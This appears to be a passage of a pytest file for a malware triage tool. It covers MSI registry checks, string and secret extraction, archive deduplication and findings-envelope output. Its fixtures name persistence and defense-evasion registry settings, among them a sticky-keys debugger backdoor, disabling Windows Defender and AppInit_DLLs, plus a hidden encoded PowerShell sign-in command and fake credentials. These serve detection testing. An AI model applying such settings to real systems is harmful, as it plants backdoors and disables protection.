    later, taken, lines = msi_module.starts(_msi_tables(_LATER, **settings))
    assert later == {"service": 2, "shortcut in the startup folder": 1, "program at sign-in": 2}
    assert not taken
    assert lines == ["-service", "[INSTALLDIR]a.exe /quiet", "--help", "[INSTALLDIR]a.exe", "b.exe"]


_TAKEN = [
    ("SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\sethc.exe", "Debugger", "cmd.exe"),
    ("SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\SilentProcessExit\\a.exe", "MonitorProcess", "b.exe"),
    ("SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon", "Shell", "explorer.exe,a.exe"),
    ("SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Windows", "AppInit_DLLs", "a.dll"),
    ("SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Exclusions\\Paths", "C:\\", "0"),
    ("SOFTWARE\\Policies\\Microsoft\\Windows Defender", "DisableAntiSpyware", "#1"),
    ("SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection", "DisableRealtimeMonitoring", "#1"),
    ("SYSTEM\\CurrentControlSet\\Control\\Lsa", "Notification Packages", "zz.dll")]


@pytest.mark.parametrize("key, name, value", _TAKEN)
def test_a_package_that_changes_what_windows_starts_is_held(write, key, name, value):
    report = analyse(write("a.msi", _starting_msi({"Registry": [{"Root": 2, "Key": key, "Name": name, "Value": value}]})))
    found = next(f for f in report.findings if f["key"] == "msi_takes_over")
    assert found["severity"] == "medium" and value not in found["detail"]
    # The same place, for something else.
    other = analyse(write("b.msi", _starting_msi({"Registry": [
        {"Root": 2, "Key": key.replace("Exclusions", "Other"), "Name": "Version", "Value": "#1"}]})))
    assert not any(f["key"] == "msi_takes_over" for f in other.findings)


def test_what_a_package_takes_over_is_said_once_with_how_often(write):
    rows = [{"Root": 2, "Key": k, "Name": n, "Value": v} for k, n, v in (_TAKEN[0], _TAKEN[0], _TAKEN[3])]
    report = analyse(write("a.msi", _starting_msi({"Registry": rows})))
    detail = next(f for f in report.findings if f["key"] == "msi_takes_over")["detail"]
    assert detail.endswith("it puts a library into every program, starts another program in place of one (2 times)")


def test_turning_defender_on_is_not_turning_it_off():
    key = "SOFTWARE\\Policies\\Microsoft\\Windows Defender"
    tables = _msi_tables({"Registry": [{"Root": 2, "Key": key, "Name": "DisableAntiSpyware", "Value": v} for v in ("#0", "")]})
    assert msi_module.starts(tables) == ({}, {}, [])


def test_an_ordinary_service_is_low_and_a_hidden_command_at_sign_in_is_held(write):
    plain = analyse(write("a.msi", _starting_msi(_LATER)))
    found = next(f for f in plain.findings if f["key"] == "msi_starts_by_itself")
    assert found["severity"] == "low" and "2 service(s)" in found["detail"]
    assert plain.severity == "low" and plain.children[0].filename == "startup.txt"
    held = analyse(write("b.msi", _starting_msi({"Registry": [
        {"Root": 1, "Key": _RUN_KEY, "Name": "a", "Value": "powershell -w hidden -enc " + _ENCODED}]})))
    assert held.severity == "medium"


def test_a_table_that_is_not_as_it_is_described_is_said_to_be(write):
    tables = _msi_tables(_LATER)
    tables["Registry"] += b"x"
    body = _cfb({**{"\u4840" + _msi_name(k): v for k, v in tables.items()}, _msi_name("Binary.a"): b"small"},
                ole_module._MSI_CLSIDS[0])[0]
    report = analyse(write("a.msi", bytes(body)))
    assert any("start later does not read" in note for note in report.thin().values())
    assert [c.filename for c in report.children] == ["Binary.a"]


def test_a_file_is_waited_for_a_little_at_a_time(monkeypatch):
    """A wait with no end hears no Ctrl+C on Windows."""
    asked, real = [], parallel_module.wait

    def watched(futures, timeout=None):
        asked.append(timeout)
        if len(asked) == 3:
            futures[0].set_result("done")
        return real(futures, timeout=0)
    monkeypatch.setattr(parallel_module, "wait", watched)
    assert parallel_module._result(parallel_module.Future()) == "done"
    assert len(asked) == 3 and all(timeout and timeout <= 1 for timeout in asked)


# v0.7.44: quicker, and the same.

import gc

_SAID = [
    b"http://a.example/x", b"ftps://b.example/yy", b"someone@mail.example.org", b"10.20.30.40", b"HKLM\\Software\\A",
    b"HKEY_LOCAL_MACHINE\\SOFTWARE\\B", b"Global\\one_mutex", b"Local\\another", b"C:\\Windows\\a.dll", b"/usr/lib/a.so",
    b"PATH=/tmp/b", b"CreateRemoteThread", b"__VirtualAllocEx", b"LoadLibraryW", b"DnsQuery_A", b"WINEXEC", b"?WinExec@@YAX",
    b"kernel32.dll,CreateRemoteThread", b"_CreateRemoteThread@28", b"1WinExec", b"password=hunter2hunter2", b"API_KEY: 'zxcv8765qwer'",
    b"aB3dE5gH7jK9mN1pQ3sT5vW7", b"AKIA" + b"QWERTYUIOPASDFGH", b"ghp_" + b"a1B2" * 9, b"xoxb-1234567890-abcdefghij",
    b"-----BEGIN RSA PRIVATE KEY-----", b"the word secret alone", b"client_secret=YOUR_CLIENT_SECRET"]
_UNSAID = [b"D$(H;L$ u", b"AWAVAUATH", b"just some words here", b"??_7type_info@@6B@", b"operator<=>", b"%s: %d items",
           b"SomeOrdinaryFunctionName", b"a.b.c", b"1.2 of 3", b"key/value", b"x" * 1500, b"no\\path", b"@@@@@@", b"......"]


def _strings_of(data, chunk):
    extractor, ctx = strings_module.StringsExtractor(), {"size": len(data), "family": "pe", "header": data[:8192]}
    extractor.begin(None, ctx, DEFAULT_CONFIG)
    for at in range(0, len(data), chunk):
        extractor.feed(data[at:at + chunk])
    found = extractor.finish(None, ctx, DEFAULT_CONFIG)
    return found, extractor.findings(found, DEFAULT_CONFIG)


def test_what_is_passed_over_is_what_had_nothing_in_it(monkeypatch):
    """The same with the quick check and without: over strings that have
    something and strings that have not, whole, cut, joined and repeated."""
    rng = random.Random(90)
    for number in range(60):
        parts = []
        for _ in range(rng.randrange(20, 400)):
            text = rng.choice(_SAID + _UNSAID)
            if rng.random() < 0.2:
                text = text[:rng.randrange(1, len(text) + 1)] + rng.choice(_SAID + _UNSAID)
            if rng.random() < 0.3:
                text = text.decode().encode("utf-16-le")
            parts.append(text + rng.choice((b"\0", b"\0\0", b"\x01", b"\xff\xfe")))
        data, chunk = b"".join(parts), rng.choice((17, 1000, 1 << 20))
        quick = _strings_of(data, chunk)
        with monkeypatch.context() as patched:
            patched.setattr(strings_module, "_is_quiet", lambda run, least: False)
            patched.setattr(strings_module, "_REMEMBERED", 0)
            assert _strings_of(data, chunk) == quick, number


def test_every_string_with_something_in_it_is_read():
    assert not any(strings_module._is_quiet(text, 24) for text in _SAID)
    assert not any(strings_module._is_quiet(name.encode() + end, 24) for name in apis.STRING_INDEX
                   for end in (b"", b"A", b"W", b"_A", b"_W"))
    for name in apis.STRING_INDEX:
        assert not strings_module._is_quiet(b"?" + apis.display(name).encode() + b"@@YAX", 24)
    assert sum(strings_module._is_quiet(text, 24) for text in _UNSAID) >= 10


def test_a_secret_that_is_there_twice_is_found_twice():
    secret = b"AKIA" + b"QWERTYUIOPASDFGH"
    found, _ = _strings_of(b"\0".join([secret, b"C:\\a\\b.h"] * 2 + [b""]), 1000)
    assert [c["offset"] for c in found["secrets"]["candidates"]] == [0, 30]
    assert found["windows_paths"] == ["C:\\a\\b.h"] and found["ascii_count"] == 4


def test_the_wide_pattern_finds_what_the_plain_one_does():
    plain = re.compile(rb"(?<![\x20-\x7e])(?:[\x20-\x7e]\x00){4,}")
    extractor = strings_module.StringsExtractor()
    extractor.begin(None, {"size": 1, "family": "pe", "header": b""}, {**DEFAULT_CONFIG, "strings_min_length": 4})
    rng = random.Random(91)
    for _ in range(400):
        data = bytes(rng.choice((0, 0, 0, 65, 66, 32, 200, 10)) for _ in range(rng.randrange(400)))
        assert [m.span() for m in extractor._wide_re.finditer(data)] == [m.span() for m in plain.finditer(data)]


def test_the_table_of_terms_gives_the_same_number():
    rng = random.Random(92)
    for total in (1, 2, 255, 4096, 8192, 8193, 20_000):
        for _ in range(20):
            counts = [0] * 256
            for _ in range(total if total < 3000 else 3000):
                counts[int(rng.random() ** 3 * 256)] += 1
            left = total - sum(counts)
            counts[rng.randrange(256)] += left
            assert entropy_from_counts(counts, total) == \
                -sum((c / total) * math.log2(c / total) for c in counts if c) + 0.0


@needs_pefile
def test_a_program_that_was_read_leaves_nothing_behind(write, monkeypatch):
    """Its objects refer to one another, so without a word they stay until
    Python looks for such, and it is not made to look after each one."""
    import weakref
    kept, looked = [], []

    class Watched(pe_module._pefile.PE):
        def __init__(self, *args, **kwargs):
            super().__init__(*args, **kwargs)
            kept.append((weakref.ref(self), self.__data__))
    monkeypatch.setattr(pe_module._pefile, "PE", Watched)
    path = write("a.exe", _HELD)
    gc.disable()
    try:
        monkeypatch.setattr(gc, "collect", lambda *a: looked.append(1))
        analyse(path)
        assert kept[0][0]() is None and kept[0][1].closed and not looked
    finally:
        gc.enable()
    path.unlink()


def _analyses(monkeypatch):
    done, real = [], pipeline_module.analyse

    def counted(path, *args, **kwargs):
        done.append(Path(path).name)
        return real(path, *args, **kwargs)
    monkeypatch.setattr(pipeline_module, "analyse", counted)
    return done


def test_the_same_file_twice_is_analysed_once_and_reported_for_both(write, monkeypatch):
    inner = _zip_bytes([("deep.exe", _HELD), ("note.txt", _TEXT)])
    files = [("x86/a.zip", inner), ("x64/a.zip", inner), ("x64/b.zip", inner), ("x64/a.txt", b"one"), ("x86/a.txt", b"two")]
    path = write("a.zip", _zip_bytes(files))
    done = _analyses(monkeypatch)
    report = pipeline_module.analyse(path)
    assert [c.path for c in report.children] == ["a.zip!/" + name for name, _ in files]
    assert done.count("a.zip") == 2         # the outer one, and one of the two
    assert done.count("b.zip") == 1 and done.count("a.txt") == 2 and done.count("deep.exe") == 2
    first, second, third = report.children[:3]
    same = lambda r: [r.severity, r.filename, r.data["hashes"], r.findings, [c.path for c in r.children]]
    assert same(first) == same(second) and third.filename == "b.zip"
    assert [c.path for c in third.children] == ["b.zip!/deep.exe", "b.zip!/note.txt"]
    assert [e["bytes_staged"] for e in report.data["archive"]["entries"][:3]] == [len(inner)] * 3
    json.dumps(report.to_dict())


def test_a_repeated_file_does_not_use_up_the_budget(write):
    big = random.Random(93).randbytes(50_000)
    files = [(f"{n}/same.bin", big) for n in range(9)] + [("setup.exe", _HELD)]
    config = {**DEFAULT_CONFIG, "archive_max_total_bytes": 120_000}
    report = analyse(write("a.tar", _tar_bytes(files)), config=config)
    assert len(report.children) == 10 and not report.data["archive"]["truncated"]
    assert not any(key.startswith("_") for key in report.data["archive"])


def test_a_file_seen_at_another_depth_is_looked_at_again(write):
    """What it came to there can depend on how deep it was, and where it was
    unpacked there is deleted by now."""
    files = [("a.zip", _zip_bytes([("1/same.txt", _TEXT), ("2/same.txt", _TEXT)])), ("b.zip", _zip_bytes([("c.zip", _zip_bytes([("same.txt", _TEXT)]))]))]
    report = analyse(write("a.zip", _zip_bytes(files)))
    assert not report.is_unfinished
    assert [r.filename for r in _all_reports(report)].count("same.txt") == 3


def test_what_an_installer_has_twice_is_given_room_once(write):
    big = random.Random(94).randbytes(40_000)
    files = [("same.bin", big), ("a.txt", _TEXT), ("same.bin", big), ("setup.exe", _HELD), ("same.bin", big),
             ("other.bin", big[:20_000])]
    report = analyse(write("a.exe", _inno(files, solid=False)),
                     config={**DEFAULT_CONFIG, "archive_max_total_bytes": 100_000})
    archive = report.data["archive"]
    assert not archive["truncated"] and archive["member_count"] == 8
    assert [c.filename for c in report.children].count("same.bin") == 1
    assert _sha256_of(_HELD) in {c.data["hashes"]["sha256"] for c in report.children}
    assert sum(bool(e.get("repeated")) for e in archive["entries"]) == 2


def test_a_repeated_file_that_is_gone_is_said_to_be(write, monkeypatch):
    """The first of the two is what is left on the disk, until it is not."""
    real = pipeline_module.analyse

    def taken(path, *args, **kwargs):
        if Path(path).name == "same.bin":
            Path(path).unlink()
            raise PermissionError(13, "an antivirus has it")
        return real(path, *args, **kwargs)
    monkeypatch.setattr(pipeline_module, "analyse", taken)
    report = pipeline_module.analyse(write("a.zip", _zip_bytes([("a/same.bin", _TEXT), ("b/same.bin", _TEXT)])))
    assert not report.children and len(report.unfinished) == 2


# v0.7.45: Findings Envelope 1.0, the format Shadowfax reads.
#
# The emitter had tests of its own while the consumer refused all it wrote:
# they compared maltriage with maltriage's idea of the format. So the rules
# are written out here as Shadowfax states them, and where a checkout of
# Shadowfax is at hand its own validator is asked too.

def _assert_is_1_0(envelope):
    assert envelope["envelope_version"] == "1.0"
    assert re.fullmatch(r"\d{4}-\d\d-\d\dT\d\d:\d\d:\d\dZ", envelope["generated"])
    assert envelope["source"]["tool"] == "maltriage" and envelope["source"]["version"]
    assert envelope["subject"]["kind"] == "file"
    assert isinstance(envelope["subject"]["id"], str) and envelope["subject"]["id"]
    assert "label" not in envelope["subject"], "the label of a file is its name"
    ids = [f["id"] for f in envelope["findings"]]
    assert len(ids) == len(set(ids))
    for finding in envelope["findings"]:
        assert re.fullmatch(r"[0-9a-f]{16}", finding["id"])
        assert re.fullmatch(r"[a-z][a-z0-9_]*", finding["key"])
        assert finding["severity"] in SEVERITIES
        for field in ("title", "evidence"):
            assert isinstance(finding[field], str) and finding[field].strip(), field
        assert isinstance(finding["validated"], bool)
        assert isinstance(finding["data"], dict)
        if "mitre" in finding:
            assert re.match(r"T\d{4}(\.\d{3})? - \w", finding["mitre"])


def _envelopes_of_many_kinds(write):
    bodies = {
        "invoice.pdf": build_pe(), "header.pdf": b"MZ" + b"\x00" * 512,
        "a.elf": build_elf(needed=["libc.so.6"], runpath="/tmp/x"),
        "random.bin": os.urandom(65536), "a.txt": _LETTER,
        "strings.bin": b"\x00https://example.com/x\x00VirtualAllocEx\x00WriteProcessMemory\x00",
        "carrier.pdf": b"%PDF-1.4\n" + build_pe() + b"\n%%EOF\n",
        "outer.zip": _zip_bytes([("inner.zip", _zip_bytes([("invoice.pdf", _PE_BYTES)])),
                                 ("../../up.exe", _HELD)]),
    }
    return envelope_module.to_envelopes([analyse(write(n, b)) for n, b in bodies.items()])


def test_what_is_written_is_envelope_1_0(write):
    envelopes = _envelopes_of_many_kinds(write)
    assert len(envelopes) > 8 and any(e["findings"] for e in envelopes)
    for envelope in envelopes:
        _assert_is_1_0(json.loads(json.dumps(envelope)))


def test_an_id_is_made_the_way_the_specification_says(write):
    envelope = to_envelope(analyse(write("invoice.pdf", b"MZ" + b"\x00" * 512)))
    finding = next(f for f in envelope["findings"] if f["key"] == "extension_mismatch")
    raw = f"maltriage|{envelope['subject']['id']}|extension_mismatch|{finding['data']['discriminator']}"
    assert finding["id"] == hashlib.sha256(raw.encode()).hexdigest()[:16]


def test_a_second_scan_gives_every_finding_the_same_id(write):
    """What lets a consumer skip a file it was given yesterday. The name and
    the place of the file are no part of it."""
    first = to_envelope(analyse(write("invoice.pdf", _PE_BYTES)))
    again = to_envelope(analyse(write("statement.pdf", _PE_BYTES)))
    assert first["findings"]
    assert [f["id"] for f in first["findings"]] == [f["id"] for f in again["findings"]]


def test_two_findings_of_one_kind_have_two_ids():
    """One id used twice has the whole envelope refused."""
    report = Report(path="/x/a.bin", filename="a.bin", size_bytes=1)
    report.data["hashes"] = {"sha256": "00" * 32}
    report.findings = [mk_finding("pe", "no_imports", text) for text in ("one", "two", "three")]
    envelope = to_envelope(report)
    _assert_is_1_0(envelope)
    assert [f["title"] for f in envelope["findings"]] == ["one", "two", "three"]


def test_a_file_that_could_not_be_hashed_still_has_an_id():
    def unread(path):
        return to_envelope(Report(path=path, filename="a.bin", size_bytes=1,
                                  errors={"hashes": "PermissionError: no"}))
    one, two = unread("/home/someone/a.bin"), unread("/home/someone/b.bin")
    _assert_is_1_0(one)
    assert one["subject"]["id"].startswith("unhashed:")
    assert one["subject"]["id"] != two["subject"]["id"]
    assert "someone" not in json.dumps(one) and one["incomplete"]


def test_a_rule_with_two_techniques_names_the_first_and_keeps_both():
    report = Report(path="/x/a.bin", filename="a.bin", size_bytes=1)
    report.data["hashes"] = {"sha256": "00" * 32}
    report.findings = [mk_finding("yara", "yara_match", "matched", mitre=["T1055", "T1106"])]
    finding = to_envelope(report)["findings"][0]
    assert finding["mitre"] == "T1055 - Process Injection"
    assert finding["data"]["mitre"] == ["T1055", "T1106"]


def _shadowfax() -> Path | None:
    """A checkout of Shadowfax: named by SHADOWFAX_REPO, or beside this one."""
    named = os.environ.get("SHADOWFAX_REPO")
    if named:
        assert (Path(named) / "envelope.py").is_file(), f"no Shadowfax at SHADOWFAX_REPO={named}"
        return Path(named).resolve()
    beside = Path(__file__).resolve().parents[2]
    return next((beside / name for name in ("Shadowfax", "shadowfax", "SHADOWFAX")
                 if (beside / name / "envelope.py").is_file()), None)


_ASK_SHADOWFAX = """
import json, sys
import detectors, envelope
for line in sys.stdin:
    envelope.validate(json.loads(line), detectors.NATIVE_CATEGORIES,
                      reserved_tools=frozenset({detectors.TOOL_NAME}))
    print("accepted")
"""


@pytest.mark.skipif(_shadowfax() is None, reason="no checkout of Shadowfax beside this one")
def test_shadowfax_accepts_what_is_written(write):
    """Shadowfax's own validator, in a process of its own because its modules
    have bare names and one of them is called `envelope` as well."""
    envelopes = _envelopes_of_many_kinds(write)
    asked = subprocess.run([sys.executable, "-c", _ASK_SHADOWFAX], cwd=_shadowfax(),
                           input="".join(json.dumps(e) + "\n" for e in envelopes),
                           capture_output=True, text=True, timeout=60)
    assert asked.returncode == 0, asked.stderr
    assert asked.stdout.split() == ["accepted"] * len(envelopes)


@pytest.mark.skipif(_shadowfax() is None, reason="no checkout of Shadowfax beside this one")
def test_no_key_belongs_to_a_shadowfax_detector():
    """Shadowfax refuses a finding that uses the name of one of its own."""
    asked = subprocess.run(
        [sys.executable, "-c", "import detectors; print(*detectors.NATIVE_CATEGORIES)"],
        cwd=_shadowfax(), capture_output=True, text=True, timeout=60)
    assert asked.returncode == 0, asked.stderr
    theirs = set(asked.stdout.split())
    assert theirs and not theirs & _every_finding_key()


# --------------------------------------------------------------------------- RAR (v0.7.46)


def _rar_files():
    """What the archives below hold: made here, so that it need not be kept."""
    calls = bytearray(b"MZ" + bytes(58) + b"\x40\0\0\0PE\0\0\x4c\x01" + bytes(58))
    for i in range(420):    # calls to a few places, as a program has
        calls += bytes((0x55, 0x8B, 0xEC, 0x83, 0xEC, i * 7 & 0x3C, 0x90)[:4 + i % 4])
        calls += b"\xe8" if i % 3 else b"\xe9"
        calls += ((i * i % 13) * 4096 - len(calls) & 0xFFFFFFFF).to_bytes(4, "little")
    sound, level = bytearray(), 0
    for i in range(1500):
        level += (i * 37 % 101 - 50) // 3 - level // 8
        sound += (level * 9 & 0xFFFF).to_bytes(2, "little") + (level * 5 & 0xFFFF).to_bytes(2, "little")
    picture = bytes((x * 3 + y * 2 + c * 40 + (x * y % 5)) & 255
                    for y in range(32) for x in range(40) for c in range(3))
    itanium = bytearray()
    for i in range(300):
        slots = (5 << 37 | (0x4000 - i & 0xFFFFF) << 13 | i % 7) << 87 | (i % 5) << 46 | 0x11
        itanium += slots.to_bytes(16, "little")
    arm = b"\x7fELF\x01\x01\x01" + bytes(9) + b"\x02\0\x28\0\x01" + bytes(31) + b"".join((0xE1A00000 + i % 9).to_bytes(4, "little")
                   + (0xEB000000 | (i * i % 11) * 512 - i * 2 - 14 & 0xFFFFFF).to_bytes(4, "little")
                   for i in range(700))
    text = "".join(f"{i}: the {('quick', 'slow', 'late')[i % 3]} {('fox', 'dog')[i % 2]} "
                   f"said {i * i % 97} things\n" for i in range(260)).encode()
    # Repeats from far back, and rows of one length that differ here and there.
    rows = b"".join((i * i % 251).to_bytes(4, "little") + bytes(range(i % 7, i % 7 + 28)) + (i // 3 % 199).to_bytes(16, "big")
                    for i in range(500))
    far = text[:3000] + rows + bytes(290_000) + text[1000:2800] + rows[5000:9000] + text[:2500]
    return {"far.bin": far, "calls.exe": bytes(calls), "sound.wav": bytes(sound), "picture.bmp": picture,
            "itanium.exe": bytes(itanium), "arm.elf": arm, "words.txt": text,
            "folder/\u00fcber \u0416.txt": text[:900], "folder/b.txt": text[:900], "empty.txt": b"", "zeros.bin": bytes(9000)}


#: Made with RAR 4.2 and 6.23 from the files above, one for each way they pack.
#: Those of RAR 2 were packed for this, since nothing makes them any more, and
#: unRAR 7 finds them right.
_RARS = {
    "rar 4, far back":
        "UmFyIRoHAM+QcwAADQAAAAAAAABdk3RgkCkA5ggAALT2BAADh4VEOJOJml0dNQcApIEAAGZhci5iaW4AwA4d1RVQ"
        "iV/FAWFMSCYlMCY7UEEVFvl3zDYimNUBUBMCCYFELLLC0CyyzI4RUcAiKIphcAo9kfDq+Cvp1jOuCRkWPWMjIdYs"
        "jHxXwZEjHwfP9P6qD1/dWfubYzn7slexXpzVVqtarlfa1qqrVa9N/4z591vdVqsWvtXucub1uc381uT+8+cu63H1"
        "mz1ljWWtvZ6nXVmr2G2rLbUWeqrK3/39LPX2Vtd538Fra02G1rNVsLL+Cs6HNdD9tNRs7Ga258Oa/+Z9VLcsIcz4"
        "9Y5Oo//FqH8j75mV1Dmc0asnNfUtVKqp4n1L+U6qnmjUT1YQunUXxOraqnyvqFp0bqHqdXVZPs+lUqV9VTqlXVC8"
        "+qpuYtQjdfDpRhVGYxSqqhYUIZThdfNgKwjdTKzXVsanV1QvOqyioVLiuro1YUY5XxqfPjk+N2E2d3QjU+ZAoxqw"
        "5vSlHSbAinGqdQtYVVQo1P4ivq4vNdSqVKsL3TqXFfVhfaEwuquLddXc3J9WULCOUKsop0M//Bn0y0VYZ/OmMVYZ"
        "anRqF6uMvRqVJ8bn0+ZlWGTX10cjpOmMRua91YZewr45zNKdDm5G6U2rfRulNZx0pTIKOlQvQjc1xQjpMkqEbmWV"
        "CNzYUUI6TMS9WGXm/pUI3N/0UI6T5jEbozIFWGTNmv6MdJs9ajG5gVqMbozWcdJhU0Y3MOmjG5tCxRjpNo2aMbm0"
        "rNGN0ZllHSod0qsMvNq2aUbm1rVKOk2vbpRuZhbpVYZM+a4jpMyu0o3QmQI3M0qpR1mwIjczadONzN8px0mcNU43"
        "M46pxua1T6uoTVObczpqnG5nXinHSbAKu2OzJurDL/yeNR0medWEdKNQvG5nvLCPtz3/Kc/cLjcrndLr0F2u/Q3i"
        "83q93y+9F0d+v+AwPSYLB4Tm+o9ef/71rC/1q7lDiPjho9rtDiPjh/6oVfP+XfczwxHN7YKHEfGsj2xUOI+PSx97"
        "hOk8R3DJLhnVx1S47dceAuXsLl8K5fcudzXPFrnmF0166cJdPeXX8V1wi65l0G5dB7LoPvXbELtol24K7/6Xe/Lv"
        "oHQ8N0P2Ohxq8bJeP8Lxe15068+0vN1XrSr17a9X1e7Re/kXvHL5v185a+aRff8r7Wr7xnRXl0W6dF+To7F0f+3R"
        "6FfvnX7Nr98q/5xf/oX/RsB9rAa1gP0YHeMDf2B5LpMe6T5nSWTBXFguOwWQYPlMHu2DxLCfGwmxfxgEQwvxQTC2"
        "7C4xhvqYbfMNlmH/Zh/dYe2YivYj82I9xWbhWZRWXh0v0ul5DpbV02VdNgXTfgxPvsTxWJ2jFZ9ip7FYB0/6un+t"
        "0/wMX/di+Ixe9YzasZZsZpnUZ51GadRl2NybG5FzPUR6nJwTqcu6mC9VnoJ1WmdVZur2rq966viMdKDnjvggmO+t"
        "1n6uswDrJ7rc+62UZHut4sErffVv4K3Ap2VTrVOlHSrvpgldeFdlFfuFf7iv/NPlH8n20En+6ofsoZZQ3yj9SjKb"
        "mo28EpfEpYVS2Kn8aniVOU4QsOVBLDILDjsfcWPsmP+Z10px113JgnXX9kN4yH6MhrXX/a6+U5k6/6IJ2Gcdh8rs"
        "M2yPzsjoWRlOjslYwTJfkyW6ZO8snxmTrWUlOuMppIJlOWyu/ZXHMr8jLWjLSncWW9uCZfSsvdWX9p2Ondje3Yyc"
        "BnZbKCdljXZfY7Phuz0Ds78zEnBtmODBMxomZxDM/ezPss1uWak4YM1hIJ2n4u0952nCdrr3a5h2snEV21zgnbfc"
        "7b4Wb9hm+Aze3ZyTi0zmdgmcyTOzmdxTO4J298dvJxvdvcoJnufZ7npPEf7n9Ec/coJn7sz98aDBNBimglMzoclB"
        "NDnWh1TuNu7jgO49hopTU9F90E0VzaPFtHmGj17ueE7mUbvc/jBNJhGkzLSblpfZaX72llHn02igmm4LTf6ae/NP"
        "oGn4bupTaPdY2Cd1snd/4d3e3d6dqPaaiU33qNLBO89t3l9d5aNT8jU45qZTiXVcuCarSNV/lY1qx4yxvLVynJ+r"
        "/KCauxWX+1loVl87WZtrJTnnWZyCWf0LPRrP7Wt1rW/o1sp1Hrr/BNdyWux60+ZaWS0uLvZTs3vchBO95TX7tr8S"
        "1/xthsWwlO99h8UE2Nu2OMbH6lrvlrllrJwQ7L3YJsrZsq9bfmtvcW24bOThL2d4gmz+lb8hb2q3yraYFtJOHXae"
        "/BNrxW12ja59tp7bYBtpOJ97f64Jt/gbf+7ccRuN63G1bmTjJ9udNBNznm6zTdZdusm3eRfvWI7vJwTvsu76UxO+"
        "z0E7/TO/s3fyfh3wN7BPA4jwJQd4PwQTwfreD+rwpPyP4U+CeFn28lGRvOLBN577w/weHJ+cfDysE8S1eJKOl4n0"
        "wTxbw8XKPFk/Te99yCb3829lH88a2gnje68b9njyfsXx99BPH+p5EpubyLeCeR8TycK8mT93+T8cE32Jb6U4Q33K"
        "gnlZB5XHeVJyGd/ZQTf/M38px0/L5ME8u/vL3jgSckP3A1sE4H2vMlOZPM+iCeZnHm/K82Tk2+b88E4OhcGU6O4N"
        "jBPO/J526edJyl+FxoJwq1wpTrjz9JBPP5bz9+9CTlg+h8kE9C0cOU7i4ftwTh6VxLq4knLr4mngnFvbiycBnF2U"
        "E42Ncb7HGk5ivH0EE49+ceTg29HgwT0dE9HEPSk5n/pezBPS3L05OGD08JBPT/F6nvPUk5tPqa+CcjMORJxFci5w"
        "T1fuer8L1ZOcm/W4EE9bbvWk4tHyc7BOTknJnPXk53r9fBQT174/tJxvP+3Pc71AAAAAAAAAAAAAAAAAAAAAAAAA"
        "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAEP+PO9QAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
        "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAEPzneoAAAAAAAAAAAAAAAAAAAAh/e53qAAAAAAAAAAA"
        "AAAAh8lzufaSsCs53Pr4GAAQ+P53PuzmAQ+5/8TEPXsAQAcA",
    "rar 5, far back":
        "UmFyIRoHAQDKCwyNDAEFCAAHAQGAgICAAJofKAwnAgMLs5AABLTtE6SDAoeFRDiAFQEHZmFyLmJpbgoDE4f1L2uz"
        "giwUyLUvCDd3VEUiVvJHVuKAjgBBUwIioKP8Abw3ve1FQRFRxAoCKYHCCIImJETA4hUcAiKIphcY8keji9CvZxjO"
        "OCRkWPGMjI8YsjHpXoZFjHoez7VBPOPI1vycvk8leivOSNdl6rBrVXX6tautarXZfpD9qru6q6urqvkub3L1c3f3"
        "VyfPRO5NzcXmInbbOdiaWon9jtInZUe4iafXz85Exf/PJP0U9T39p/RanoaOpiZyjnv6KtEctUe6HX7adeLabo5b"
        "f9X/Kt+7Ry3T1TjRj7lnDzfq7xq4u+WGc/DZVuOWY/1urH90zH5YUf87RbpSfrSLZj/2yizRNqv40as5+27lVY2Z"
        "j+OWqi7dmPPBZwm2yOjCKYeLo5ZkI7cIx0i2ysinab++lw1i000aqLtGdCnCsI1app2wnGyabt043TbtWt04TTd4"
        "MjCad3nRynRWRZ0mnSiztmQjH39FmzOLy1cqrGYXp0rCNmYXtwoXxnFmrW8xuzoR2nHDOhTRGf4DOnhKzMM7aPF0"
        "ZhnjphRdnGXYVWN023dXeMwzDZqnE6NHi6Jt4xMwy7tsnLvR04vMTblW7dJty8WJ0cvBlJ0UXcJt4wjhOjwdThNv"
        "CVOE2rKs4TopSXZhl1eqnCbV7rOE6N3i6Jth4MjMMwrVdsJ0VrvGE2oF4wm2HixOihWGE2odhhNq2L1hOitmywm1"
        "bVlhNsPCVJ0Vecswy6t2y5Tat6+cp0Vv2nKbUotOWYZhu8YROilVtym3DwZE2pZccp1VkWTal0dJtS/jpOimDp0m"
        "1MPTpNvFuN/8EI8Vl5amTp0m1MvZ0nRWRGdcbeDzMMu8NHSdFNPTtOjCi6bU18dp+Py/ml6vb09vl8fb7fr/gH5/"
        "wMBA4LB4SCg4SFwsNhoe89J63r/xXmH/tU9o4T44hPa/I4T44n+xnIH+cOrvwiLztDI4T4xKe2MRwnxxSfm9tFvM"
        "XuNL3Jj1OD1VD1ZD31R77w9+wfHwfMcPkiXyiL5aF87Y++8fYcfdEX2sL71i++0v0QX6XL9Zl//cv8EX+VMBamA9"
        "RgMiP1MP36j9AD/Nj/1x/fTAzJgewYHBEBQkB4SAypA2JA/IgZgwX7GCizBXBg38wdaYP4GEnTCfwYSWILyEFpyC"
        "8RByRB+Ug9WQnrISgIT5kLXELBkLdGFzBhfGYWeIZ6Ia5IaMMN6DDbkw0UQ/gIekPtkRIYfvoTD1Bh8eYjzmIsDE"
        "Z4xP1MT2jE05ENiI+JEdkiasic6RL8YrzGK6JiqUxceYuFMX7iK7hFW5FbcxkoYxuYyEMb9DG+kxvdMd+hjrYx1e"
        "Y+pMfPmPmjIakyGjMhIGRjjI5wu/SRyUchMlIGSQuT1KEyc0ZOfMpUmUrzKWxlVwcyvdQmV9JlvoZaEMs3MvKGXX"
        "FQy9uhIvuEX7iLhRpHjSlGi4yRr5kI1fhrnRtVjbsjb4jdcbw3p0I37Q4+o4zw4sBjzjC59MYqEI5745w45pB14B"
        "1FDpc4QO/QhHcYO7kzD0ZieMx4zMrnHTM3SEzMGRlcRnzIygM16zNLnMjNeVCZuSM34jN6cznkM5LGcXHHI2dQkb"
